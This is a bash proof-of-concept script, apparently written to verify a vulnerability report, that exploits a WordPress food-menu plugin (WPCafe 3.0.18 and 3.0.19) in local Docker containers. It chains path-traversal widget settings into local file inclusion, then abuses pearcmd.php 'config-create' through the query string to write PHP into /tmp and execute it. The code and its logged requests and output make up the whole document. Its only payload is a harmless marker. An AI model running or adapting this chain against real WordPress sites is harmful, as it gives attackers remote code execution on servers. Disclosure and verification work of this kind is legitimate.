#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"

EV="evidence"
mkdir -p "$EV"
S1="$EV/rce-stage1-write.log"
S2="$EV/rce-stage2-exec.log"
RES="$EV/rce-result.txt"
: > "$S1"; : > "$S2"; : > "$RES"

P_PEARC="$(printf '../%.0s' $(seq 1 9))usr/local/lib/php/pearcmd"
P_MARKER="$(printf '../%.0s' $(seq 1 9))tmp/rce-marker"
CODE='<?=chr(87).chr(80).chr(67).chr(65).chr(70).chr(69).chr(45).chr(82).chr(67).chr(69).chr(45).php_uname().chr(45).array_values(posix_getpwuid(posix_geteuid()))[0]?>'

termid() {
  docker exec "$1" wp term get product_cat lab-menu --field=term_id --allow-root --path=/var/www/html 2>/dev/null || echo 0
}

settings_for() {
  case "$1" in
    wpc-menu|wpc-location-menu) printf '{"food_menu_style":"%s"}' "$2" ;;
    wpc-menu-tab|wpc-food-location) printf '{"food_tab_menu_style":"%s","food_menu_tabs":[{"post_cats":[%s],"tab_title":"Lab Tab"}]}' "$2" "$3" ;;
  esac
}

make_page() {
  local cont="$1" wtype="$2" settings="$3" title="$4"
  local data b64
  data=$(printf '[{"id":"s","elType":"section","settings":[],"elements":[{"id":"c","elType":"column","settings":{"_column_size":100},"elements":[{"id":"w","elType":"widget","widgetType":"%s","settings":%s}]}]}]' "$wtype" "$settings")
  b64=$(printf '%s' "$data" | base64 -w0)
  docker exec -e B64="$b64" -e T="$title" "$cont" wp eval '
    $d = base64_decode( getenv("B64") );
    $id = wp_insert_post( [ "post_type"=>"page", "post_status"=>"publish", "post_title"=>getenv("T"), "post_name"=>"rce-".substr(md5(uniqid("",true)),0,10) ] );
    update_post_meta( $id, "_elementor_data", wp_slash($d) );
    update_post_meta( $id, "_elementor_edit_mode", "builder" );
    update_post_meta( $id, "_elementor_template_type", "wp-page" );
    update_post_meta( $id, "_elementor_version", "3.30.0" );
    echo get_permalink($id);
  ' --allow-root --path=/var/www/html | tr -d '\r'
}

run_case() {
  local cont="$1" port="$2" wtype="$3" label="$4"
  local tid s1page s2page target url body count excerpt
  tid=$(termid "$cont")
  s1page=$(make_page "$cont" "$wtype" "$(settings_for "$wtype" "$P_PEARC" "$tid")" "RCE stage1")
  s2page=$(make_page "$cont" "$wtype" "$(settings_for "$wtype" "$P_MARKER" "$tid")" "RCE stage2")
  target="${s1page#*://127.0.0.1:${port}}"
  target="${target}?+config-create+/${CODE}+/tmp/rce-marker.php"

  docker exec "$cont" rm -f /tmp/rce-marker.php

  {
    echo "================================================================================"
    echo "CASE: $label"
    echo "container : $cont  (http://127.0.0.1:$port)"
    echo "sink      : widgetType=$wtype  style=$P_PEARC"
    echo "method    : LFI includes /usr/local/lib/php/pearcmd.php; register_argc_argv=On"
    echo "            PHP argv from query string (raw, '+'-separated)"
    echo "request   : GET $target"
    echo "code      : $CODE"
    echo "------------------------------------------------------------------ response --"
    echo "request line: GET $target HTTP/1.1"
    python3 rawget.py 127.0.0.1 "$port" "$target" 2>/dev/null | head -c 4000
    echo
    echo "------------------------------------------------------------------ written file --"
    docker exec "$cont" sh -c 'ls -l /tmp/rce-marker.php 2>&1; echo "--- embedded code ---"; grep -a -o "<?=[^?]*?>" /tmp/rce-marker.php 2>&1 | head -1'
    echo
  } >> "$S1"

  url="http://127.0.0.1:${port}${s2page#*://127.0.0.1:${port}}"
  body=$(curl -sS "$url")
  marker=$(printf '%s' "$body" | grep -o 'WPCAFE-RCE-[^/]*' | head -1)
  exec_user="${marker##*x86_64-}"
  verdict="NO-FIRE"
  [ -n "$marker" ] && verdict="FIRED"

  {
    echo "================================================================================"
    echo "CASE: $label"
    echo "container : $cont  (http://127.0.0.1:$port)"
    echo "method    : LFI includes the staging file /tmp/rce-marker.php (style=$P_MARKER)"
    echo "request   : GET $url"
    echo "marker    : ${marker:-<none>}"
    echo "exec_user : ${exec_user:-<none>}"
    echo "verdict   : $verdict"
    echo "------------------------------------------------------------------ response --"
    printf '%s\n' "$body" | grep -o '.\{0,30\}WPCAFE-RCE-[^/]*' | head -1
    echo
  } >> "$S2"

  {
    echo "$label | sink_widget=$wtype | stage1_file=$(docker exec "$cont" sh -c 'test -f /tmp/rce-marker.php && echo yes || echo no') | marker=${marker:-none} | exec_user=${exec_user:-none} | VERDICT=$verdict"
  } >> "$RES"

  echo "RESULT $label widget=$wtype -> $verdict | ${marker:-no marker}"
}

echo "[*] RCE chain: LFI -> pearcmd.php config-create -> include marker"
echo "[*] Payload code: $CODE"
echo

run_case wp19 8019 wpc-location-menu "wp19 3.0.19 Sink B (wpc-location-menu)"
run_case wp19 8019 wpc-menu-tab      "wp19 3.0.19 Sink C (wpc-menu-tab)"
run_case wp18 8018 wpc-menu          "wp18 3.0.18 Sink A (wpc-menu)"

echo
echo "[*] Saved:"
echo "    $S1"
echo "    $S2"
echo "    $RES"
